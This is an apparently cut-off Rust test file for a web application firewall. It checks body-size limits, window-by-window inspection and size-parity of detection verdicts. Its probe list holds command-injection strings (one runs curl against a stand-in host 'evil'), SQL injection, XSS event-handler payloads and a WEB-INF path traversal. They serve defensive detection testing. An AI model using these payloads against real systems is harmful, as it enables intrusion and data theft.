//! B58: Lane 1 reads every body window up to a data limit
//! (`content_security.body.max_data_bytes`), refuses a larger body with 413
//! `BODY-LIMIT-001`, does not count multipart file payloads or opaque binary
//! bodies against the limit, and adds a per-MiB allowance to its deadline.
//!
//! Every request goes through the real `WafEngine` built from the shipped
//! `configs/default.toml`, CRS loaded, with a benign browser `User-Agent`: the
//! header phase first, then the body in the gateway's windows (64 KiB, each
//! after the first replaying the last 4 KiB of the one before) at their true
//! offsets, on one `ContentInspectionState`. A body sent with a declared
//! `Content-Length` carries it on every phase; a chunked body declares `0`, as
//! the gateway records it. The Lane 1 and Lane 2 clocks are frozen unless a
//! test arms them, so no verdict depends on the speed of the machine.
//!
//! The size-parity matrix is the contract: a value blocked in a one-window
//! body is blocked in the same body padded to 70 KB, to 900 KB, and sent
//! chunked, with the value in the last window; a value that passes in the
//! small body passes in the large ones too. The rows are the shapes only Lane
//! 1 detects (the regression audit's RA-03 probe). Rows whose small-body
//! verdict is a pass (the blank-before-separator shapes of RA-02) are another
//! batch's; the matrix compares verdicts, so they change together when that
//! batch lands, without an edit here.

// Each case's verdict is printed: the per-case output is the evidence a red
// or green run leaves behind.
#![allow(clippy::print_stdout)]

use std::collections::HashMap;
use std::fmt::Write as _;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use bytes::Bytes;
use waf_common::config::{AppConfig, load_config};
use waf_common::metrics::{self, MetricsConfig};
use waf_common::{HostConfig, Phase, RequestCtx, WafAction, WafDecision};
use waf_engine::checks::content_security::{Lane1CpuClock, Lane2Clock};
use waf_engine::engine::BodyWindow;
use waf_engine::{ContentInspectionState, RuntimeContentSecurityConfig, WafEngine, WafEngineConfig};
use waf_storage::Database;

type TestResult = Result<(), Box<dyn std::error::Error>>;
type AnyError = Box<dyn std::error::Error>;

const BROWSER_UA: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 \
                          (KHTML, like Gecko) Chrome/120.0 Safari/537.36";

/// The gateway's window and the bytes each later window replays.
const WINDOW: usize = 64 * 1024;
const OVERLAP: usize = 4 * 1024;

const MIB: usize = 1024 * 1024;

/// The shipped `content_security.body.max_data_bytes`.
const DATA_LIMIT: usize = MIB;

const BOUNDARY: &str = "----WebKitFormBoundaryB58windows";

/// Held by every test that reads the metrics registry.
static SERIAL: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

// ─── Engine ──────────────────────────────────────────────────────────────────

fn shipped_config() -> Result<AppConfig, AnyError> {
    std::env::set_current_dir(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../.."))?;
    Ok(load_config("configs/default.toml")?)
}

fn frozen_clock() -> Lane2Clock {
    let frozen = Instant::now();
    Lane2Clock::from_fn(move || frozen)
}

/// Merge `patch` into `base`, object by object.
fn merge(base: &mut serde_json::Value, patch: &serde_json::Value) {
    match (base, patch) {
        (serde_json::Value::Object(base), serde_json::Value::Object(patch)) => {
            for (key, value) in patch {
                merge(base.entry(key.clone()).or_insert(serde_json::Value::Null), value);
            }
        }
        (base, patch) => *base = patch.clone(),
    }
}

/// The shipped engine with `patch` merged into its `[content_security]`, the
/// Lane 1 deadline on `wall` and `cpu`, and Lane 2's clock frozen.
fn engine_on(patch: &serde_json::Value, wall: Lane2Clock, cpu: Lane1CpuClock) -> Result<WafEngine, AnyError> {
    let _ = metrics::init(&MetricsConfig::default());
    let config = shipped_config()?;
    let mut source = serde_json::to_value(&config.content_security)?;
    merge(&mut source, patch);
    let mut content_security = RuntimeContentSecurityConfig::compile(&serde_json::from_value(source)?)?;
    content_security.lane2_clock = frozen_clock();
    content_security.lane1_clock = wall;
    content_security.lane1_cpu_clock = cpu;
    let engine = WafEngine::new(
        Arc::new(Database::connect_lazy_for_tests()?),
        WafEngineConfig {
            content_security,
            owasp: config.owasp.clone(),
            audit_log: config.audit_log,
            ..WafEngineConfig::default()
        },
    );
    if engine.owasp_check().rule_count() < 100 {
        return Err("the shipped CRS did not load".into());
    }
    Ok(engine)
}

/// [`engine_on`] with the Lane 1 clocks frozen.
fn engine_with(patch: &serde_json::Value) -> Result<WafEngine, AnyError> {
    engine_on(patch, frozen_clock(), Lane1CpuClock::from_fn(|| Duration::ZERO))
}

fn shipped_engine() -> Result<WafEngine, AnyError> {
    engine_with(&serde_json::json!({}))
}

/// A host with every detector on, rate limiting off (the tests send many
/// requests from one address), and `log_only_mode` as given.
fn host(log_only: bool) -> Arc<HostConfig> {
    let mut host = HostConfig {
        code: "h1".into(),
        host: "shop.example".into(),
        guard_status: true,
        log_only_mode: log_only,
        ..HostConfig::default()
    };
    host.defense_config.cc = false;
    Arc::new(host)
}

/// [`host`] without the CRS: what Lane 1 reads decides alone.
fn lane1_only_host() -> Arc<HostConfig> {
    let mut host = (*host(false)).clone();
    host.defense_config.owasp_set = false;
    Arc::new(host)
}

// ─── Requests ────────────────────────────────────────────────────────────────

/// How the body's length reaches the WAF.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Length {
    /// A `Content-Length`, carried on every phase.
    Declared,
    /// Chunked: the gateway records a declared length of `0`.
    Chunked,
}

struct Req {
    /// The request line's method.
    method: &'static str,
    /// The query string.
    query: String,
    /// `None`: no `Content-Type` header at all.
    content_type: Option<String>,
    body: Vec<u8>,
    length: Length,
}

impl Req {
    /// A `POST`.
    fn new(content_type: &str, body: Vec<u8>, length: Length) -> Self {
        Self {
            method: "POST",
            query: String::new(),
            content_type: Some(content_type.to_string()),
            body,
            length,
        }
    }

    /// A `POST` without a `Content-Type` header.
    const fn untyped(body: Vec<u8>, length: Length) -> Self {
        Self {
            method: "POST",
            query: String::new(),
            content_type: None,
            body,
            length,
        }
    }

    /// The same request with `query` as its query string.
    fn with_query(mut self, query: String) -> Self {
        self.query = query;
        self
    }

    /// The same request with `method` on its request line.
    const fn with_method(mut self, method: &'static str) -> Self {
        self.method = method;
        self
    }

    /// The same request with an empty `Content-Type` header.
    fn with_empty_type(mut self) -> Self {
        self.content_type = Some(String::new());
        self
    }

    fn declared(&self) -> u64 {
        match self.length {
            Length::Declared => u64::try_from(self.body.len()).unwrap_or(u64::MAX),
            Length::Chunked => 0,
        }
    }

    fn ctx(&self, host: &Arc<HostConfig>, preview: &[u8]) -> RequestCtx {
        let mut headers = HashMap::from([
            ("user-agent".to_string(), BROWSER_UA.to_string()),
            ("accept".to_string(), "*/*".to_string()),
            ("host".to_string(), "shop.example".to_string()),
        ]);
        if let Some(content_type) = &self.content_type {
            headers.insert("content-type".to_string(), content_type.clone());
        }
        match self.length {
            Length::Declared => headers.insert("content-length".to_string(), self.body.len().to_string()),
            Length::Chunked => headers.insert("transfer-encoding".to_string(), "chunked".to_string()),
        };
        RequestCtx {
            req_id: "lane1-large-bodies".into(),
            client_ip: std::net::IpAddr::from([203, 0, 113, 58]),
            client_port: 0,
            method: self.method.into(),
            host: "shop.example".into(),
            port: 443,
            path: "/api/v1/items".into(),
            query: self.query.clone(),
            headers,
            body_preview: Bytes::copy_from_slice(preview),
            content_length: self.declared(),
            is_tls: true,
            host_config: Arc::clone(host),
            geo: None,
        }
    }
}

/// The gateway's windows of `body`: `(offset, bytes)`.
fn windows(body: &[u8]) -> Vec<(usize, &[u8])> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    while pos < body.len() {
        let start = pos.saturating_sub(OVERLAP);
        let end = (pos + WINDOW).min(body.len());
        out.push((start, body.get(start..end).unwrap_or_default()));
        pos = end;
    }
    out
}

/// Where a decision was taken.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum At {
    Header,
    /// The window's index and offset.
    Window(usize, usize),
}

struct Step {
    at: At,
    decision: WafDecision,
    /// Body target bytes the Lane 1 detectors had scanned after the step,
    /// summed over the detectors.
    body_scanned: u64,
}

struct Walk {
    steps: Vec<Step>,
    state: ContentInspectionState,
}

impl Walk {
    /// The block that ended the request, if one did.
    fn block(&self) -> Option<&Step> {
        self.steps
            .iter()
            .find(|step| matches!(step.decision.action, WafAction::Block { .. }))
    }

    fn blocked(&self) -> bool {
        self.block().is_some()
    }

    /// The decisions other than a plain allow.
    fn events(&self) -> Vec<&Step> {
        self.steps
            .iter()
            .filter(|step| !matches!(step.decision.action, WafAction::Allow))
            .collect()
    }

    fn describe(&self) -> String {
        self.block().map_or_else(
            || format!("ALLOW after {} windows", self.steps.len().saturating_sub(1)),
            |step| format!("BLOCK {} at {:?}", describe(&step.decision), step.at),
        )
    }
}

fn rule_id(decision: &WafDecision) -> Option<&str> {
    decision.result.as_ref().and_then(|r| r.rule_id.as_deref())
}

const fn status(decision: &WafDecision) -> Option<u16> {
    match decision.action {
        WafAction::Block { status, .. } => Some(status),
        _ => None,
    }
}

fn describe(decision: &WafDecision) -> String {
    let rule = decision
        .result
        .as_ref()
        .map(|r| r.rule_id.clone().unwrap_or_else(|| r.rule_name.clone()))
        .unwrap_or_default();
    match decision.action {
        WafAction::Allow => format!("allow {rule}"),
        WafAction::Block { status, .. } => format!("{status} {rule}"),
        WafAction::LogOnly => format!("log-only {rule}"),
        WafAction::Redirect { .. } => format!("redirect {rule}"),
        WafAction::Respond { status, .. } => format!("respond {status} {rule}"),
    }
}

/// The header phase, then every window, on one state, until a block. `arm`
/// runs before each phase with the window's index (`None` for the header).
async fn walk_armed(engine: &WafEngine, host: &Arc<HostConfig>, req: &Req, arm: impl FnMut(Option<usize>)) -> Walk {
    walk_cut(engine, host, req, &windows(&req.body), arm).await
}

/// [`walk`] over the given windows of the body.
async fn walk_windows(engine: &WafEngine, host: &Arc<HostConfig>, req: &Req, windows: &[(usize, &[u8])]) -> Walk {
    walk_cut(engine, host, req, windows, |_| {}).await
}

/// [`walk_armed`] over the given windows of the body.
async fn walk_cut(
    engine: &WafEngine,
    host: &Arc<HostConfig>,
    req: &Req,
    windows: &[(usize, &[u8])],
    mut arm: impl FnMut(Option<usize>),
) -> Walk {
    let mut state = engine.new_content_inspection_state();
    let mut steps = Vec::new();
    arm(None);
    let mut ctx = req.ctx(host, &[]);
    let decision = engine.inspect_with_state(&mut ctx, &mut state).await;
    let blocked = matches!(decision.action, WafAction::Block { .. });
    steps.push(Step {
        at: At::Header,
        decision,
        body_scanned: state.lane1_scanned_bytes().1,
    });
    if blocked {
        return Walk { steps, state };
    }
    for (index, &(offset, window)) in windows.iter().enumerate() {
        arm(Some(index));
        let mut ctx = req.ctx(host, window);
        let decision = engine
            .inspect_body_window(
                &mut ctx,
                &mut state,
                BodyWindow {
                    offset: u64::try_from(offset).unwrap_or(u64::MAX),
                },
            )
            .await;
        let blocked = matches!(decision.action, WafAction::Block { .. });
        steps.push(Step {
            at: At::Window(index, offset),
            decision,
            body_scanned: state.lane1_scanned_bytes().1,
        });
        if blocked {
            break;
        }
    }
    Walk { steps, state }
}

async fn walk(engine: &WafEngine, host: &Arc<HostConfig>, req: &Req) -> Walk {
    walk_armed(engine, host, req, |_| {}).await
}

// ─── Bodies ──────────────────────────────────────────────────────────────────

fn pct(s: &str) -> String {
    s.bytes().fold(String::new(), |mut out, b| {
        if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) {
            out.push(char::from(b));
        } else {
            let _ = write!(out, "%{b:02X}");
        }
        out
    })
}

fn json_string(s: &str) -> String {
    s.chars().fold(String::new(), |mut out, c| {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            c => out.push(c),
        }
        out
    })
}

/// A `multipart/form-data` body of `parts`: `(name, filename, value)`.
fn multipart(parts: &[(&str, Option<&str>, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    for (name, filename, value) in parts {
        out.extend_from_slice(format!("--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"{name}\"").as_bytes());
        if let Some(filename) = filename {
            out.extend_from_slice(
                format!("; filename=\"{filename}\"\r\nContent-Type: application/octet-stream").as_bytes(),
            );
        }
        out.extend_from_slice(b"\r\n\r\n");
        out.extend_from_slice(value);
        out.extend_from_slice(b"\r\n");
    }
    out.extend_from_slice(format!("--{BOUNDARY}--\r\n").as_bytes());
    out
}

fn multipart_type() -> String {
    format!("multipart/form-data; boundary={BOUNDARY}")
}

/// The body types of the matrix.
#[derive(Debug, Clone, Copy)]
enum Kind {
    Json,
    Form,
    Multipart,
    TextPlain,
}

impl Kind {
    fn content_type(self) -> String {
        match self {
            Self::Json => "application/json".to_string(),
            Self::Form => "application/x-www-form-urlencoded".to_string(),
            Self::Multipart => multipart_type(),
            Self::TextPlain => "text/plain".to_string(),
        }
    }

    /// `value` as the `host` member, after `pad` bytes of a `pad` member.
    fn body(self, pad: usize, value: &str) -> Vec<u8> {
        let fill = "A".repeat(pad);
        match self {
            Self::Json => format!(r#"{{"pad":"{fill}","host":"{}"}}"#, json_string(value)).into_bytes(),
            Self::Form => format!("pad={fill}&host={}", pct(value)).into_bytes(),
            Self::Multipart => multipart(&[("pad", None, fill.as_bytes()), ("host", None, value.as_bytes())]),
            Self::TextPlain => format!("pad {fill}\nhost {value}").into_bytes(),
        }
    }
}

/// The shapes only Lane 1 detects (RA-03 probe, verbatim).
const LANE1_ONLY_ROWS: &[&str] = &[
    "127.0.0.1|id",
    "127.0.0.1\nid",
    "127.0.0.1;w'h'oami",
    "127.0.0.1;c'u'rl http://evil/x",
    "-1 UNION ALL SELECT username,password FROM users",
    "-1 union(select password from users)",
    "x' or'1'='1",
    "1 or 1=1",
    "<details open ontoggle=alert(1)>",
    "<a onpointerover=alert(1)>x</a>",
    "..;/..;/WEB-INF/web.xml",
];

/// The pad of the one-window body.
const SMALL_PAD: usize = 32;

/// `// B57`: rows that pass even in a one-window `text/plain` body, because
/// the value follows a blank (`host 1 or 1=1`, the regression audit's
/// RA-02). That is B57's to fix, not a size question: the matrix still
/// holds them to parity, but does not require their small body to block.
const B57_SMALL_PASSES: &[(&str, &str)] = &[
    ("TextPlain", "127.0.0.1|id"),
    ("TextPlain", "127.0.0.1\nid"),
    ("TextPlain", "127.0.0.1;w'h'oami"),
    ("TextPlain", "127.0.0.1;c'u'rl http://evil/x"),
    ("TextPlain", "1 or 1=1"),
];

/// The large variants: label, pad, length.
const LARGE: [(&str, usize, Length); 3] = [
    ("70 KB", 70_000, Length::Declared),
    ("900 KB", 900_000, Length::Declared),
    ("900 KB chunked", 900_000, Length::Chunked),
];

// ─── 1. Size parity ──────────────────────────────────────────────────────────

/// Every row in `kind`: the verdict of each large variant equals the
/// one-window body's.
async fn size_parity(kind: Kind) -> TestResult {
    let engine = shipped_engine()?;
    let host = host(false);
    let mut wrong = Vec::new();
    let mut small_blocks = 0;
    for row in LANE1_ONLY_ROWS {
        let shown = row.escape_debug().to_string();
        let small = walk(
            &engine,
            &host,
            &Req::new(&kind.content_type(), kind.body(SMALL_PAD, row), Length::Declared),
        )
        .await;
        println!("{kind:?} small {shown}: {}", small.describe());
        if small.blocked() {
            small_blocks += 1;
        } else if !B57_SMALL_PASSES.contains(&(format!("{kind:?}").as_str(), *row)) {
            // The matrix is not passed by a small body that misses the row.
            wrong.push(format!("{kind:?} small {shown}: {}", small.describe()));
        }
        for (label, pad, length) in LARGE {
            let req = Req::new(&kind.content_type(), kind.body(pad, row), length);
            let large = walk(&engine, &host, &req).await;
            println!("{kind:?} {label} {shown}: {}", large.describe());
            if large.blocked() != small.blocked() {
                wrong.push(format!(
                    "{kind:?} {label} {shown}: small {}, large {}",
                    small.describe(),
                    large.describe()
                ));
            }
        }
    }
    println!(
        "{kind:?}: {small_blocks} of {} rows block in the small body",
        LANE1_ONLY_ROWS.len()
    );
    assert!(
        wrong.is_empty(),
        "small bodies that pass, or verdicts that depend on the body size: {wrong:#?}"
    );
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn size_parity_json() -> TestResult {
    size_parity(Kind::Json).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn size_parity_form() -> TestResult {
    size_parity(Kind::Form).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn size_parity_multipart_field() -> TestResult {
    size_parity(Kind::Multipart).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn size_parity_text_plain() -> TestResult {
    size_parity(Kind::TextPlain).await
}

// ─── 2. The data limit ───────────────────────────────────────────────────────

/// One series of the exposition, `0` when it has not been created yet.
fn series(name_and_labels: &str) -> Result<u64, AnyError> {
    let text = metrics::encode().ok_or("metrics are not initialised")??;
    let prefix = format!("{name_and_labels} ");
    Ok(text
        .lines()
        .find_map(|line| line.strip_prefix(prefix.as_str()))
        .map(|value| value.trim().parse())
        .transpose()?
        .unwrap_or(0))
}

const REJECT: &str = r#"prxwaf_budget_events_total{subsystem="request_body",limit="data_limit_reject"}"#;
const FORWARD: &str = r#"prxwaf_budget_events_total{subsystem="request_body",limit="data_limit_forward"}"#;
const LANE1_BODY_SKIP: &str = r#"prxwaf_budget_events_total{subsystem="lane1_body",limit="max_body_bytes"}"#;

fn body_bytes(class: &str) -> String {
    format!(r#"prxwaf_request_body_bytes_total{{class="{class}"}}"#)
}

/// `(rejected, forwarded)` so far.
fn limit_events() -> Result<(u64, u64), AnyError> {
    Ok((series(REJECT)?, series(FORWARD)?))
}

/// A benign JSON document of exactly `len` bytes.
fn benign_json(len: usize) -> Vec<u8> {
    let mut body = String::from("{\"items\":[");
    let mut i = 0;
    while body.len() + 200 < len {
        let _ = write!(
            body,
            "{{\"id\":{i},\"name\":\"Trail runner {i}\",\"price\":89.5,\"tags\":[\"shoes\",\"outdoor\"]}},"
        );
        i += 1;
    }
    body.push_str("{\"note\":\"");
    while body.len() + 3 < len {
        body.push('x');
    }
    body.push_str("\"}]");
    while body.len() < len {
        body.push(' ');
    }
    body.push('}');
    body.truncate(len);
    body.into_bytes()
}

/// Assert `decision` is the data-limit refusal of `n` data bytes of `class`.
fn assert_limit_refusal(decision: &WafDecision, n: usize, class: &str) {
    assert_eq!(status(decision), Some(413), "{}", describe(decision));
    let result = decision.result.as_ref();
    assert_eq!(result.and_then(|r| r.rule_id.as_deref()), Some("BODY-LIMIT-001"));
    assert_eq!(
        result.map(|r| r.rule_name.as_str()),
        Some("Request body over the inspection limit")
    );
    assert_eq!(result.map(|r| r.phase), Some(Phase::Owasp));
    assert_eq!(
        result.map(|r| r.detail.as_str()),
        Some(
            format!("content_security.body.max_data_bytes: {n} data bytes over the {DATA_LIMIT} byte limit ({class})")
                .as_str()
        )
    );
}

/// A declared body one byte over the limit is refused in the header phase,
/// before any window, and counted once.
#[tokio::test]
async fn a_declared_body_over_the_limit_is_refused_in_the_header_phase() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let before = limit_events()?;
    let req = Req::new("application/json", benign_json(DATA_LIMIT + 1), Length::Declared);
    let over = walk(&engine, &host(false), &req).await;
    let block = over.block().ok_or("refused")?;
    assert_eq!(block.at, At::Header, "before any window");
    assert_eq!(over.steps.len(), 1, "no window was inspected");
    assert_limit_refusal(&block.decision, DATA_LIMIT + 1, "parsed");
    assert_eq!(limit_events()?, (before.0 + 1, before.1), "counted once");

    // The same body at the limit passes every window.
    let req = Req::new("application/json", benign_json(DATA_LIMIT), Length::Declared);
    let at = walk(&engine, &host(false), &req).await;
    assert!(!at.blocked(), "{}", at.describe());
    assert_eq!(at.steps.len(), 17, "the header phase and 16 windows");
    Ok(())
}

/// A chunked body is refused at the window that takes it over the limit, and
/// every window before it was read by Lane 1.
#[tokio::test]
async fn a_chunked_body_over_the_limit_is_refused_at_the_crossing_window() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let before = limit_events()?;
    let len = DATA_LIMIT + DATA_LIMIT / 10;
    let req = Req::new("application/json", benign_json(len), Length::Chunked);
    let walk = walk(&engine, &host(false), &req).await;
    let block = walk.block().ok_or("refused")?;
    // Windows 0..=15 bring exactly 1 MiB; window 16 brings 64 KiB more.
    assert_eq!(block.at, At::Window(16, 16 * WINDOW - OVERLAP));
    assert_limit_refusal(&block.decision, 17 * WINDOW, "parsed");
    let scanned: Vec<u64> = walk.steps.iter().map(|step| step.body_scanned).collect();
    assert!(
        scanned.windows(2).take(16).all(|pair| pair.first() < pair.get(1)),
        "every window up to the limit was scanned: {scanned:?}"
    );
    assert_eq!(
        scanned.get(16),
        scanned.get(17),
        "the crossing window is refused before it is scanned"
    );
    assert_eq!(limit_events()?, (before.0 + 1, before.1));
    Ok(())
}

/// Under `over_data_limit = "allow"` the request passes, degraded and counted
/// once; Lane 1 reads nothing past the limit.
#[tokio::test]
async fn allow_forwards_the_body_and_lane1_stops_at_the_limit() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = engine_with(&serde_json::json!({"body": {"over_data_limit": "allow"}}))?;
    let before = limit_events()?;
    let len = DATA_LIMIT + DATA_LIMIT / 10;
    for length in [Length::Declared, Length::Chunked] {
        let req = Req::new("application/json", benign_json(len), length);
        let walk = walk(&engine, &host(false), &req).await;
        assert!(!walk.blocked(), "{length:?}: {}", walk.describe());
        assert!(walk.events().is_empty(), "{length:?}: no decision but allow");
        assert_eq!(walk.steps.len(), 19, "{length:?}: every window");
        assert!(walk.state.is_degraded(), "{length:?}: degraded");
        let scanned: Vec<u64> = walk.steps.iter().map(|step| step.body_scanned).collect();
        assert!(
            scanned.windows(2).take(16).all(|pair| pair.first() < pair.get(1)),
            "{length:?}: every window up to the limit was scanned: {scanned:?}"
        );
        assert_eq!(
            scanned.get(16),
            scanned.last(),
            "{length:?}: nothing past the limit: {scanned:?}"
        );
    }
    assert_eq!(limit_events()?, (before.0, before.1 + 2), "once per request");
    Ok(())
}

/// In a `log_only` host the refusal is logged once, and Lane 1 does no more
/// work on the request, which is degraded.
#[tokio::test]
async fn a_log_only_host_logs_the_limit_once_and_stops_lane1() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let before = limit_events()?;
    let len = DATA_LIMIT + DATA_LIMIT / 10;
    let mut expected_at = Vec::new();
    for length in [Length::Declared, Length::Chunked] {
        let req = Req::new("application/json", benign_json(len), length);
        let walk = walk(&engine, &host(true), &req).await;
        assert!(!walk.blocked(), "{length:?}: {}", walk.describe());
        let events = walk.events();
        assert_eq!(events.len(), 1, "{length:?}: one log-only decision");
        let event = events.first().ok_or("an event")?;
        assert!(matches!(event.decision.action, WafAction::LogOnly));
        assert_eq!(rule_id(&event.decision), Some("BODY-LIMIT-001"));
        expected_at.push(event.at);
        let after = walk
            .steps
            .iter()
            .skip_while(|step| step.at != event.at)
            .map(|step| step.body_scanned)
            .collect::<Vec<_>>();
        assert!(
            after.windows(2).all(|pair| pair.first() == pair.get(1)),
            "{length:?}: no Lane 1 work after the refusal: {after:?}"
        );
        assert!(walk.state.is_degraded(), "{length:?}: degraded");
    }
    assert_eq!(
        expected_at,
        [At::Header, At::Window(16, 16 * WINDOW - OVERLAP)],
        "declared: header phase; chunked: the crossing window"
    );
    assert_eq!(limit_events()?, (before.0 + 2, before.1), "once per request");
    Ok(())
}

/// In a `log_only` host the window that crosses the limit is still read by
/// the CRS: the refusal is logged and counted, Lane 1 reads no more, and the
/// CRS decides on that window's payload. A refusing host answers the same
/// request with the 413 at that window.
#[tokio::test]
async fn a_log_only_host_still_feeds_the_crossing_window_to_the_crs() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let row = "1' UNION SELECT password FROM users-- -";
    let body = format!(r#"{{"pad":"{}","q":"{row}"}}"#, "A".repeat(16 * WINDOW + 100)).into_bytes();
    let req = Req::new("application/json", body, Length::Chunked);
    let crossing = At::Window(16, 16 * WINDOW - OVERLAP);

    let before = limit_events()?;
    let logged = walk(&engine, &host(true), &req).await;
    println!(
        "log_only, JSON chunked, payload in the crossing window: {}",
        logged.describe()
    );
    assert!(!logged.blocked(), "{}", logged.describe());
    let events = logged.events();
    let event = events.last().ok_or("a log-only decision")?;
    println!("  its last decision: {} at {:?}", describe(&event.decision), event.at);
    assert_eq!(event.at, crossing);
    assert!(matches!(event.decision.action, WafAction::LogOnly));
    assert!(
        rule_id(&event.decision).is_some_and(|id| id.starts_with("CRS-")),
        "the CRS read the crossing window: {}",
        describe(&event.decision)
    );
    assert_eq!(
        limit_events()?,
        (before.0 + 1, before.1),
        "the refusal is logged and counted"
    );

    let refused = walk(&engine, &host(false), &req).await;
    let block = refused.block().ok_or("refused")?;
    assert_eq!(block.at, crossing);
    assert_eq!(rule_id(&block.decision), Some("BODY-LIMIT-001"));
    Ok(())
}

/// In a `log_only` host a declared length over the limit is logged in the
/// header phase, which runs on: Lane 1 still reads the query, and its hit is
/// the phase's decision.
#[tokio::test]
async fn a_log_only_host_reads_the_header_phase_on_past_a_declared_length() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let before = limit_events()?;
    let declared = Req::new("application/json", benign_json(2 * DATA_LIMIT), Length::Declared)
        .with_query(format!("q={}", pct("-1 UNION ALL SELECT username,password FROM users")));
    let header = walk(&engine, &host(true), &declared).await;
    let event = header.events().first().copied().ok_or("a log-only decision")?;
    println!(
        "log_only, 2 MiB JSON declared, SQLi in the query: {} at {:?}",
        describe(&event.decision),
        event.at
    );
    assert_eq!(event.at, At::Header);
    assert!(
        rule_id(&event.decision).is_some_and(|id| id.starts_with("SQLI-")),
        "Lane 1 read the query: {}",
        describe(&event.decision)
    );
    assert_eq!(
        limit_events()?,
        (before.0 + 1, before.1),
        "the refusal is logged and counted"
    );
    Ok(())
}

// ─── 3. Multipart ────────────────────────────────────────────────────────────

/// Benign bytes for a file part: no line break, no boundary.
fn file_payload(len: usize) -> Vec<u8> {
    (0..len)
        .map(|i| {
            b"0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
                .get(i % 62)
                .copied()
                .unwrap_or(b'x')
        })
        .collect()
}

/// A 5 MiB file part does not count against the limit, and a field after it
/// is read by Lane 1.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn file_parts_do_not_count_and_a_field_after_one_is_read() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let file = file_payload(5 * MIB);
    let files_before = series(&body_bytes("multipart_files"))?;
    let benign = multipart(&[
        ("title", None, b"Holiday photos"),
        ("upload", Some("photos.bin"), &file),
        ("note", None, b"see you soon"),
    ]);
    let walk_benign = walk(
        &engine,
        &host(false),
        &Req::new(&multipart_type(), benign, Length::Declared),
    )
    .await;
    println!("multipart 5 MiB file, benign: {}", walk_benign.describe());
    assert!(!walk_benign.blocked(), "{}", walk_benign.describe());
    assert!(walk_benign.steps.len() > 80, "every window was inspected");
    assert!(
        series(&body_bytes("multipart_files"))? - files_before >= 5 * 1024 * 1024,
        "the file payload is counted as file bytes"
    );

    let attack = multipart(&[
        ("title", None, b"Holiday photos"),
        ("upload", Some("photos.bin"), &file),
        ("host", None, b"127.0.0.1;w'h'oami"),
    ]);
    let walk_attack = walk(
        &engine,
        &host(false),
        &Req::new(&multipart_type(), attack, Length::Declared),
    )
    .await;
    println!("multipart 5 MiB file, field after it: {}", walk_attack.describe());
    let block = walk_attack.block().ok_or("the field after the file is blocked")?;
    assert!(
        matches!(block.at, At::Window(index, _) if index >= 80),
        "in the last window: {:?}",
        block.at
    );
    Ok(())
}

/// More than 1 MiB of field text is over the limit: multipart bodies are not
/// decided in the header phase (file bytes do not count), so the window that
/// crosses it is refused.
#[tokio::test]
async fn field_text_over_the_limit_is_refused() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let text = "A".repeat(DATA_LIMIT + DATA_LIMIT / 10);
    let body = multipart(&[("comment", None, text.as_bytes())]);
    let walk = walk(
        &engine,
        &host(false),
        &Req::new(&multipart_type(), body, Length::Declared),
    )
    .await;
    println!("multipart 1.1 MiB field: {}", walk.describe());
    let block = walk.block().ok_or("refused")?;
    assert_eq!(block.at, At::Window(16, 16 * WINDOW - OVERLAP));
    assert_limit_refusal(&block.decision, 17 * WINDOW, "multipart");
    Ok(())
}

// ─── 4. Opaque types ─────────────────────────────────────────────────────────

/// Benign binary bytes that open no JSON or XML document.
fn binary(len: usize) -> Vec<u8> {
    let mut out = Vec::with_capacity(len);
    out.extend_from_slice(b"\x89PNG\r\n\x1a\n");
    let mut x: u32 = 0x9E37_79B9;
    while out.len() < len {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        out.push(x.to_le_bytes().first().copied().unwrap_or(0));
    }
    out
}

/// A 2 MiB `application/octet-stream` body is not data: it passes, counted as
/// opaque, and the Lane 1 body skip is counted as before.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_opaque_body_is_not_counted_against_the_limit() -> TestResult {
    let _serial = SERIAL.lock().await;
    let engine = shipped_engine()?;
    let skips = series(LANE1_BODY_SKIP)?;
    let opaque = series(&body_bytes("opaque"))?;
    let req = Req::new("application/octet-stream", binary(2 * MIB), Length::Declared);
    let walk = walk(&engine, &host(false), &req).await;
    println!("octet-stream 2 MiB: {}", walk.describe());
    assert!(!walk.blocked(), "{}", walk.describe());
    assert!(walk.state.is_degraded(), "Lane 1 did not read it: degraded");
    assert!(series(LANE1_BODY_SKIP)? > skips, "the Lane 1 body skip is counted");
    assert_eq!(
        series(&body_bytes("opaque"))? - opaque,
        u64::try_from(2 * MIB)?,
        "counted as opaque bytes"
    );
    Ok(())
}

/// An `application/octet-stream` body that opens a JSON document is parsed,
/// not opaque: a payload at 900 KB is read and blocked.
#[tokio::test]
async fn an_opaque_type_that_opens_json_is_read() -> TestResult {
    let engine = shipped_engine()?;
    let body = Kind::Json.body(900_000, "127.0.0.1;w'h'oami");
    let walk = walk(
        &engine,
        &host(false),
